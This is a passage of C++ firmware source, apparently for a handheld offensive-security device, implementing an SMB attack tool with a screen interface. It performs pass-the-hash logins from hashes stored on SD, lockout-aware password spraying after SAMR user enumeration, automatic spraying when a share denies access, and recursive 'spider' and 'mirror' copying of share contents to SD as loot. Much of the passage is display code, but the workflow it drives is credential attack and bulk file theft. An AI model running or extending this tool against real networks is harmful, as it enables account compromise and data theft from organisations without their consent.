    if (hashUsers_.empty()) { notice(ctx.display, "No hashes on SD", "put in smb_hashes.txt", 2600); drawShares(ctx); return; }
    pthSel_ = 0; st_ = PTH; drawPth(ctx);
  }
  void doPth(Context& ctx) {
    Display& d = ctx.display;
    notice(d, "Pass-the-hash", hashUsers_[pthSel_], 0);
    bool ok = smb_.authenticateHash(hashUsers_[pthSel_], hashVals_[pthSel_]);
    notice(d, ok ? "PtH OK" : "PtH failed", ok ? ("as " + hashUsers_[pthSel_]) : smb_.lastError, 1600);
    if (ok) probeShares(ctx);
    st_ = SHARES; selSh_ = 0; drawShares(ctx);
  }

  // <creds spray>: pre-recon SAMR feeds real users + reads the lockout threshold,
  // then a lockout-aware spray over the creds/combo wordlists (V1 iSpray).
  void runSpray(Context& ctx) {
    Display& d = ctx.display;
    int perUserCap = -1; bool passOuter = false;
    { smb2v::SamrResults R;
      if (smb2v::smbSamrEnum(smb_, R, false)) {
        if (R.users.size()) smb2v::smbFeedUsersFromEnum(R.users);
        passOuter = true;
        if (R.lockoutThreshold > 0) perUserCap = R.lockoutThreshold - 1;
      } }
    smb2v::smbEnsureCredsTemplate();
    int tried = 0; String hit; bool ok = false;
    if (perUserCap == 0) notice(d, "Lockout thr 1", "recon only, spray skipped", 2500);
    else ok = smb2v::smbSpraySeq(smb_, d, perUserCap, passOuter, &tried, &hit);
    if (ok) { notice(d, "Login OK", hit + "  (" + String(tried) + " tried)", 2500); probeShares(ctx); }
    else if (tried == 0) notice(d, "Creds file empty", "edit smb_creds.txt", 2500);
    else notice(d, "No valid cred", String(tried) + " tried", 2200);
    st_ = SHARES; selSh_ = 0; drawShares(ctx);
  }

  // credentialed NTLMv2 login, then re-enumerate shares as the new identity.
  void doLogin(Context& ctx, const String& user, const String& pass) {
    Display& d = ctx.display;
    banner(d, "Logging in...", color::White);
    bool ok = smb_.authenticateUser(user, pass);
    banner(d, ok ? ("as " + user).c_str() : "Login failed", ok ? color::Green : color::Red); delay(1200);
    if (ok) {
      // V1 denied-share path: retry the one share that needed login, then browse.
      if (pendingShare_.length()) {
        String sh = pendingShare_; pendingShare_ = "";
        if (smb_.treeConnect(sh)) { curShare_ = sh; curPath_ = "";
          if (loadDir(ctx)) { smb2v::smbLog("BROWSE " + curTarget_.toString() + " " + sh); st_ = LS; drawLs(ctx); return; }
          smb_.treeDisconnect(); }
        notice(d, "Tree connect failed", smb_.lastError, 1600);
        st_ = SHARES; selSh_ = 0; drawShares(ctx); return;
      }
      probeShares(ctx);   // re-probe access as the new identity (V1 does not re-enum)
    } else pendingShare_ = "";
    st_ = SHARES; selSh_ = 0; drawShares(ctx);
  }

  // <report+matrix>: write the recon report + access matrix to SD (V1).
  void runReport(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black); chrome(d, "report");
    d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 50), "writing matrix..."); d.flush();
    String rp = smb2v::smbWriteReport(smb_, shares_, [&](int c, int t) {
      d.fillRect(0, lay::px(d, 70), d.width(), lay::px(d, 18), color::Black); d.setText(color::Cyan, color::Black, lay::title(d));
      d.text(lay::px(d, 5), lay::px(d, 72), ("share " + String(c) + " / " + String(t)).c_str()); d.flush(); });
    banner(d, rp.length() ? "Report saved" : "Report failed", rp.length() ? color::Green : color::Red);
    delay(1800); drawShares(ctx);
  }

  // <rescan hosts>: drop the session and re-run host discovery.
  void rescan(Context& ctx) {
    smb_.close();
    hosts_.clear(); hostNames_.clear(); shares_.clear(); sel_ = 0; st_ = LIST;
    discover(ctx);
  }

  // ---- SELECT share: tree connect + ls root ----
  void openShare(Context& ctx, const String& share) {
    Display& d = ctx.display;
    banner(d, ("Open " + share).c_str(), color::White);
    if (!smb_.treeConnect(share)) {
      if (smb_.lastStatus == 0xC0000022) {   // ACCESS_DENIED: auto-spray then manual login
        smb2v::smbLog("DENIED " + curTarget_.toString() + " " + share);
        notice(d, "Access denied", share + " needs login", 1200);
        smb2v::smbEnsureCredsTemplate();
        int tried = 0; String hit;
        if (smb2v::smbSpraySeq(smb_, d, -1, false, &tried, &hit)) notice(d, "Login OK", hit, 1500);
        else if (tried > 0) notice(d, "Spray: no valid cred", String(tried) + " tried", 1500);
        if (smb_.treeConnect(share)) { curShare_ = share; curPath_ = "";
          if (loadDir(ctx)) { smb2v::smbLog("BROWSE " + curTarget_.toString() + " " + share); st_ = LS; drawLs(ctx); return; }
          smb_.treeDisconnect(); notice(d, "ls failed", smb_.lastError, 1000); st_ = SHARES; drawShares(ctx); return; }
        pendingShare_ = share; st_ = LOGIN_USER; edit_ = ""; drawInput(ctx, "LOGIN", "User (DOMAIN\\user):"); return;
      }
      notice(d, "Tree connect failed", smb_.lastError, 1500); st_ = SHARES; drawShares(ctx); return;
    }
    curShare_ = share; curPath_ = "";
    if (!loadDir(ctx)) { smb_.treeDisconnect(); notice(d, "ls failed", smb_.lastError, 1000); st_ = SHARES; drawShares(ctx); return; }
    smb2v::smbLog("BROWSE " + curTarget_.toString() + " " + share);
    st_ = LS; drawLs(ctx);
  }

  bool loadDir(Context& ctx) {
    (void)ctx; entries_.clear(); selEn_ = 0;
    return smb_.listDir(curPath_, entries_);
  }

  void onEntry(Context& ctx, const smb2v::SmbEntry& e) {
    if (e.isDir) {
      String np = curPath_.length() ? (curPath_ + "\\" + e.name) : e.name;
      String save = curPath_; curPath_ = np;
      if (!loadDir(ctx)) { curPath_ = save; loadDir(ctx); }
      drawLs(ctx);
    } else {
      // V1: file -> action submenu (Download to SD / Back), not an auto-download.
      fileEntry_ = e; fileSel_ = 0; st_ = FILE_ACT; drawFileAct(ctx);
    }
  }

  // <spider to SD>: recursive tree + loot file, after the extension picker (V1).
  void doSpider(Context& ctx) {
    String outp; long loot = 0;
    long n = smb2v::smbSpider(smb_, ctx.display, curShare_, curPath_, &outp, &loot, &spiderFilter_);
    if (n >= 0) notice(ctx.display, "Spider saved", String(n) + " items / " + String(loot) + " loot", 2500);
    else notice(ctx.display, "Spider failed", smb_.lastError, 2000);
    st_ = LS; drawLs(ctx);
  }
  // <mirror to SD>: recursive download, 10MB/file cap (V1).
  void doMirror(Context& ctx) {
    String root; long kb = 0, skip = 0;
    long nf = smb2v::smbMirror(smb_, ctx.display, curShare_, curPath_, 10UL * 1024 * 1024, &root, &kb, &skip);
    if (nf >= 0) notice(ctx.display, "Mirror done", String(nf) + " files / " + smb2v::smbHuman((uint64_t)kb * 1024), 2800);
    else notice(ctx.display, "Mirror failed", smb_.lastError, 2000);
    st_ = LS; drawLs(ctx);
  }

  void goUp(Context& ctx) {
    if (curPath_.length() == 0) { smb_.treeDisconnect(); st_ = SHARES; drawShares(ctx); return; }
    int sl = curPath_.lastIndexOf('\\');
    curPath_ = (sl >= 0) ? curPath_.substring(0, sl) : "";
    loadDir(ctx); drawLs(ctx);
  }

  // ---- #99: view a (text) file in memory, bounded for RAM and display ----
  // User asked to open text files on-device. A share file can be huge, so this
  // reads at most MAX_VIEW_BYTES, keeps at most MAX_VIEW_LINES wrapped lines,
  // maps non-printable bytes to '.', and feeds the watchdog while reading.
  void viewFile(Context& ctx, const smb2v::SmbEntry& e) {
    Display& d = ctx.display;
    String path = curPath_.length() ? (curPath_ + "\\" + e.name) : e.name;
    uint8_t fid[16]; uint64_t sz = 0;
    if (!smb_.create(path, false, fid, &sz)) { banner(d, "open failed", color::Red); delay(1000); st_ = LS; drawLs(ctx); return; }
    const uint32_t MAX_VIEW_BYTES = 16 * 1024;   // cap the read so a big file never eats the heap
    // #99: keep the file's OWN line breaks (no 52-col auto-wrap, which overlapped);
    // MAX_LINE_LEN is only a safety cap so a no-newline/binary blob can't build one
    // huge String. Long real lines are read by panning horizontally (LEFT/RIGHT).
    const int      MAX_LINE_LEN = 1024;
    const int      MAX_VIEW_LINES = 500;
    bool truncated = (sz > MAX_VIEW_BYTES);
    uint32_t toRead = truncated ? MAX_VIEW_BYTES : (uint32_t)sz;
    uint8_t* buf = (uint8_t*)malloc(2048);
    if (!buf) { smb_.closeFid(fid); banner(d, "Low memory", color::Red); delay(1000); st_ = LS; drawLs(ctx); return; }
    viewLines_.clear(); viewTop_ = 0; viewCol_ = 0;
    uint64_t off = 0; String cur = ""; bool stop = false;
    while (off < toRead && !stop) {
      uint32_t want = (toRead - off > 2048) ? 2048 : (uint32_t)(toRead - off);
      int n = smb_.readChunk(fid, off, want, buf);
      if (n <= 0) break;
      for (int i = 0; i < n; ++i) {
        char c = (char)buf[i];
        if (c == '\r') continue;
        if (c == '\n') { viewLines_.push_back(cur); cur = ""; if ((int)viewLines_.size() >= MAX_VIEW_LINES) { stop = true; break; } continue; }
        if (c == '\t') c = ' ';
        else if ((uint8_t)c < 0x20 || (uint8_t)c > 0x7e) c = '.';
        cur += c;
        if ((int)cur.length() >= MAX_LINE_LEN) { viewLines_.push_back(cur); cur = ""; if ((int)viewLines_.size() >= MAX_VIEW_LINES) { stop = true; break; } }
      }
      off += n; evilWdtFeed();
    }
    if (cur.length() && (int)viewLines_.size() < MAX_VIEW_LINES) viewLines_.push_back(cur);
    free(buf); smb_.closeFid(fid);
    if (viewLines_.empty()) viewLines_.push_back("(empty or binary)");
    if (truncated) viewLines_.push_back("-- truncated at 16KB --");
    viewBack_ = LS; st_ = VIEW; drawView(ctx);
  }

  // ---- download a file to /evil/smb/<name> ----
  void download(Context& ctx, const smb2v::SmbEntry& e) {
    Display& d = ctx.display;
    String path = curPath_.length() ? (curPath_ + "\\" + e.name) : e.name;
    uint8_t fid[16]; uint64_t sz = 0;
    if (!smb_.create(path, false, fid, &sz)) { banner(d, "open failed", color::Red); delay(1000); drawLs(ctx); return; }
    String out = "/evil/smb/" + e.name;
    fs::File f = storage().open(out.c_str(), "w", true);
    if (!f) { smb_.closeFid(fid); banner(d, "SD open failed", color::Red); delay(1000); drawLs(ctx); return; }
    uint32_t bufN = 0; uint8_t* buf = smb2v::smbIoAlloc(bufN);   // freed below, after the copy
    if (!buf) { f.close(); smb_.closeFid(fid); banner(d, "Low memory", color::Red); delay(1000); drawLs(ctx); return; }
    uint64_t off = 0; bool ok = true;
    uint32_t t0 = millis();
    while (off < sz) {
      uint32_t want = (sz - off > bufN) ? bufN : (uint32_t)(sz - off);
      int n = smb_.readChunk(fid, off, want, buf);
      if (n <= 0) { ok = (n == 0); break; }
      f.write(buf, n); off += n;
      if (millis() - t0 > 120) {   // progress
        t0 = millis();
        d.clear(color::Black); chrome(d, "get");
        d.setText(color::White, color::Black, lay::title(d));
        d.text(lay::px(d, 5), lay::px(d, 26), truncate(d, e.name, d.width() - lay::px(d, 10)).c_str());
        int pct = sz ? (int)((off * 100) / sz) : 100;
        char l[40]; snprintf(l, sizeof(l), "%u / %u KB  %d%%", (unsigned)(off/1024), (unsigned)(sz/1024), pct);
        d.setText(color::Cyan, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 52), l);
        int bw = d.width() - lay::px(d, 24);
        d.drawRect(lay::px(d, 12), lay::px(d, 70), bw, lay::px(d, 10), color::Gray);
        d.fillRect(lay::px(d, 12), lay::px(d, 70), (bw * pct) / 100, lay::px(d, 10), color::Green);
        d.flush();
      }
    }
    free(buf);
    f.close(); smb_.closeFid(fid);
    banner(d, ok ? ("Saved " + String((unsigned)(off/1024)) + "KB").c_str() : "Read error", ok ? color::Green : color::Red);
    delay(1200); drawLs(ctx);
  }

  String truncate(Display& d, const String& s, int maxW) {
    if (d.textWidth(s.c_str()) <= maxW) return s;
    String r = s; while (r.length() && d.textWidth((r + "..").c_str()) > maxW) r.remove(r.length()-1);
    return r + "..";
  }

  // ---- renderers ----
  template <typename GetRow>
  void listView(Display& d, const char* sub, int n, int sel, GetRow row) {
    d.clear(theme().menuBg); chrome(d, sub);
    if (n == 0) { d.setText(color::White, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 40), "(empty)"); d.flush(); return; }
    const int rowH = lay::px(d, 15), top = lay::px(d, 18), lines = (d.height() - top) / rowH;   // size 1.5 rows
    int start = sel - lines / 2; if (start < 0) start = 0;
    int maxS = n - lines; if (maxS < 0) maxS = 0; if (start > maxS) start = maxS;
    for (int r = 0; r < lines; ++r) {
      int i = start + r; if (i >= n) break; int y = top + r * rowH; bool f = (i == sel);
      if (f) d.fillRect(0, y, d.width(), rowH, theme().menuSelBg);
      Color fg, bg = f ? theme().menuSelBg : theme().menuBg; String txt; row(i, txt, fg);
      d.setText(f ? theme().menuTextFocus : fg, bg, lay::title(d));
      d.text(lay::px(d, 4), y + lay::px(d, 1), truncate(d, txt, d.width() - lay::px(d, 8)).c_str());
    }
    d.flush();
  }

  void draw(Context& ctx) {
    Display& d = ctx.display;
    if (st_ == NOCONN) { d.clear(color::Black); d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), d.height()/2, "Not connected to WiFi"); d.flush(); return; }
    int nh = (int)hosts_.size();
    listView(d, (String(nh) + " up").c_str(), nh + 1, sel_, [&](int i, String& t, Color& c){
      if (i >= nh) { t = "<enter IP>"; c = color::Yellow; return; }
      t = hosts_[i].toString(); if (i < (int)hostNames_.size() && hostNames_[i].length()) t += "  " + hostNames_[i];
      c = theme().menuTextUnfoc; });
  }
  void drawShares(Context& ctx) {
    Display& d = ctx.display;
    int ns = (int)shares_.size(), n = menuCount();
    static const char* acts[7] = {"<host info>", "<enum users/policy>", "<login user/pass>",
                                  "<pass the hash>", "<creds spray>", "<report+matrix>", "<rescan hosts>"};
    // V1 smbSelectList with LOCK flags: plain share rows white, <actions> yellow,
    // selected row green, and a red "LOCK" tag on locked ($ or denied) shares.
    d.clear(theme().menuBg); chrome(d, smb2v::smbBadge(smb_).c_str());
    const int rowH = lay::px(d, 15), top = lay::px(d, 18), lines = (d.height() - top) / rowH;
    int start = selSh_ - lines / 2; if (start < 0) start = 0;
    int maxS = n - lines; if (maxS < 0) maxS = 0; if (start > maxS) start = maxS;
    // Measure "LOCK" at the SAME size it is drawn below (1.5). chrome() left the
    // text size at 1.0, so measuring here without setting it first gave a width
    // ~1 char too small: the tag drew past the right edge and the share name was
    // under-truncated, wrapping the row (user's "LOCK decale d'une lettre").
    const char* lock = "LOCK";
    d.setText(color::Red, theme().menuBg, lay::title(d));
    int lockW = d.textWidth(lock);
    for (int r = 0; r < lines; ++r) {
      int i = start + r; if (i >= n) break; int y = top + r * rowH; bool f = (i == selSh_);
      if (f) d.fillRect(0, y, d.width(), rowH, theme().menuSelBg);
      Color bg = f ? theme().menuSelBg : theme().menuBg;
      String txt; Color fg; bool locked = false;
      if (i < ns) { txt = shares_[i]; fg = color::White;
        locked = (i < (int)shareLock_.size() && shareLock_[i]); }
      else { txt = acts[i - ns]; fg = color::Yellow; }
      int reserve = locked ? lockW + lay::px(d, 6) : 0;
      d.setText(f ? theme().menuTextFocus : fg, bg, lay::title(d));
      d.text(lay::px(d, 4), y + lay::px(d, 1), truncate(d, txt, d.width() - lay::px(d, 8) - reserve).c_str());
      if (locked) { d.setText(f ? theme().menuTextFocus : color::Red, bg, lay::title(d));
        d.text(d.width() - lockW - lay::px(d, 3), y + lay::px(d, 1), lock); }
    }
    d.flush();
  }
  void drawInput(Context& ctx, const char* title, const char* prompt) {
    Display& d = ctx.display; d.clear(color::Black); chrome(d, title);
    d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 30), prompt);
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 56), (edit_ + "_").c_str());
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "ENTER ok   ` back");
    d.flush();
  }
  // #99: columns that actually fit the screen at the current body size, instead
  // of a hardcoded 52 (which overflowed the 240px Cardputer and under-used the
  // 320px Core2). Derived from real width/char metrics -> correct on any screen.
  int viewCols(Display& d) {
    d.setText(color::White, color::Black, lay::body(d));
    int cw = d.textWidth("M"); if (cw < 3) cw = 6;
    int c = (d.width() - lay::px(d, 4) * 2) / cw;
    return c < 8 ? 8 : c;
  }
  void drawView(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black); chrome(d, "info");
    const int rowH = lay::px(d, 11), top = lay::px(d, 20); int lines = (d.height() - top - lay::px(d, 10)) / rowH;
    const int cols = viewCols(d);
    for (int r = 0; r < lines; ++r) {
      int i = viewTop_ + r; if (i >= (int)viewLines_.size()) break;
      d.setText(color::White, color::Black, lay::body(d));
      // #99: window the line by the horizontal offset, clamped to visible cols.
      d.text(lay::px(d, 4), top + r * rowH, viewLines_[i].substring(viewCol_, viewCol_ + cols).c_str());
    }
    // ">" marker when the current page has content past the right edge.
    int mx = 0; for (int r = 0; r < lines; ++r) { int i = viewTop_ + r; if (i >= (int)viewLines_.size()) break; if ((int)viewLines_[i].length() > mx) mx = (int)viewLines_[i].length(); }
    d.setText(color::DarkGray, color::Black, lay::body(d));
    d.text(lay::px(d, 4), d.height() - lay::px(d, 10), (viewCol_ > 0 || viewCol_ + cols < mx) ? ";.=lines ,/=cols `=back" : ";.=lines  `=back");
    d.flush();
  }
  void drawLs(Context& ctx) {
    Display& d = ctx.display;
    String sub = curShare_ + (curPath_.length() ? ("\\" + curPath_) : "");
    int ne = (int)entries_.size();
    // V1 injects <spider to SD> / <mirror to SD> action rows (yellow) above the
    // directory entries; [dir] rows are cyan, files white.
    listView(d, sub.c_str(), ne + 2, selEn_,
             [&](int i, String& t, Color& c){
               if (i == 0) { t = "<spider to SD>"; c = color::Yellow; return; }
               if (i == 1) { t = "<mirror to SD>"; c = color::Yellow; return; }
               const smb2v::SmbEntry& e = entries_[i - 2];
               t = e.isDir ? ("[" + e.name + "]") : e.name; c = e.isDir ? color::Cyan : theme().menuTextUnfoc; });
  }
  void drawPth(Context& ctx) {
    Display& d = ctx.display;
    listView(d, "from SD", (int)hashUsers_.size(), pthSel_, [&](int i, String& t, Color& c){
      t = hashUsers_[i] + "  " + hashVals_[i].substring(0, 8) + ".."; c = theme().menuTextUnfoc; });
  }
  void drawFileAct(Context& ctx) {
    Display& d = ctx.display; d.clear(theme().menuBg);
    chrome(d, smb2v::smbHuman(fileEntry_.size).c_str());
    d.setText(color::White, theme().menuBg, lay::body(d));
    d.text(lay::px(d, 4), lay::px(d, 18), truncate(d, fileEntry_.name, d.width() - lay::px(d, 8)).c_str());
    const char* it[3] = {"View (text)", "Download to SD", "Back"};   // #99
    const int rowH = lay::px(d, 15), top = lay::px(d, 34);
    for (int r = 0; r < 3; ++r) { int y = top + r * rowH; bool f = (r == fileSel_);
      if (f) d.fillRect(0, y, d.width(), rowH, theme().menuSelBg);
      Color bg = f ? theme().menuSelBg : theme().menuBg;
      d.setText(f ? theme().menuTextFocus : color::White, bg, lay::title(d)); d.text(lay::px(d, 4), y + lay::px(d, 1), it[r]); }
    d.flush();
  }
  void drawSpiderPick(Context& ctx) {
    Display& d = ctx.display; int N = smb2v::smbSpiderExtCount(); int total = N + 3;
    d.clear(theme().menuBg); chrome(d, "spider");
    const int rowH = lay::px(d, 15), top = lay::px(d, 18), lines = (d.height() - top) / rowH;
    int start = pickSel_ - lines / 2; if (start < 0) start = 0;
    int maxS = total - lines; if (maxS < 0) maxS = 0; if (start > maxS) start = maxS;
    for (int r = 0; r < lines; ++r) {
      int o = start + r; if (o >= total) break; int y = top + r * rowH; bool f = (o == pickSel_);
      if (f) d.fillRect(0, y, d.width(), rowH, theme().menuSelBg);
      Color bg = f ? theme().menuSelBg : theme().menuBg;
      String lbl; Color fg;
      if (o == 0) { bool a = true; for (int i = 0; i < N + 1; ++i) if (!spiderFilter_[i]) { a = false; break; }
        lbl = a ? "[*] ALL" : "[ ] ALL"; fg = color::Cyan; }
      else if (o >= 1 && o <= N) { lbl = String(spiderFilter_[o - 1] ? "[x] " : "[ ] ") + smb2v::SPIDER_EXTS[o - 1]; fg = color::White; }
      else if (o == N + 1) { lbl = spiderFilter_[N] ? "[x] (no ext)" : "[ ] (no ext)"; fg = color::White; }
      else { lbl = ">> START SPIDER <<"; fg = color::Yellow; }
      d.setText(f ? theme().menuTextFocus : fg, bg, lay::title(d));
      d.text(lay::px(d, 4), y + lay::px(d, 1), truncate(d, lbl, d.width() - lay::px(d, 8)).c_str());
    }
    d.flush();
  }

  St st_ = LIST;
  int sel_ = 0, selSh_ = 0, selEn_ = 0, viewTop_ = 0;
  int viewCol_ = 0;                       // #99: horizontal scroll offset in the text viewer (cols computed per-screen by viewCols())
  int pthSel_ = 0, fileSel_ = 0, pickSel_ = 0;
  std::vector<IPAddress> hosts_;
  std::vector<String> hostNames_;        // identify() result parallel to hosts_
  std::vector<String> shares_;
  std::vector<uint8_t> shareLock_;       // 1 = $-share or access denied (LOCK tag)
  std::vector<String> hashUsers_, hashVals_;  // pass-the-hash picker (from SD)
  std::vector<uint8_t> spiderFilter_;    // spider extension multi-select (N+1 flags)
  smb2v::SmbEntry fileEntry_;            // file selected in LS (FILE_ACT submenu)
  String pendingShare_;                  // share to retry after a denied-login
  std::vector<String> viewLines_;        // host-info / enum / file text viewer
  St viewBack_ = SHARES;                  // #99: where VIEW returns to (SHARES or LS)
  std::vector<smb2v::SmbEntry> entries_; // current directory listing (browse)
  IPAddress curTarget_;                  // the host of the active session
  String curShare_, curPath_;
  String edit_, pendingUser_;            // manual IP + login text entry
  smb2v::Smb2 smb_;
};

}  // namespace evil
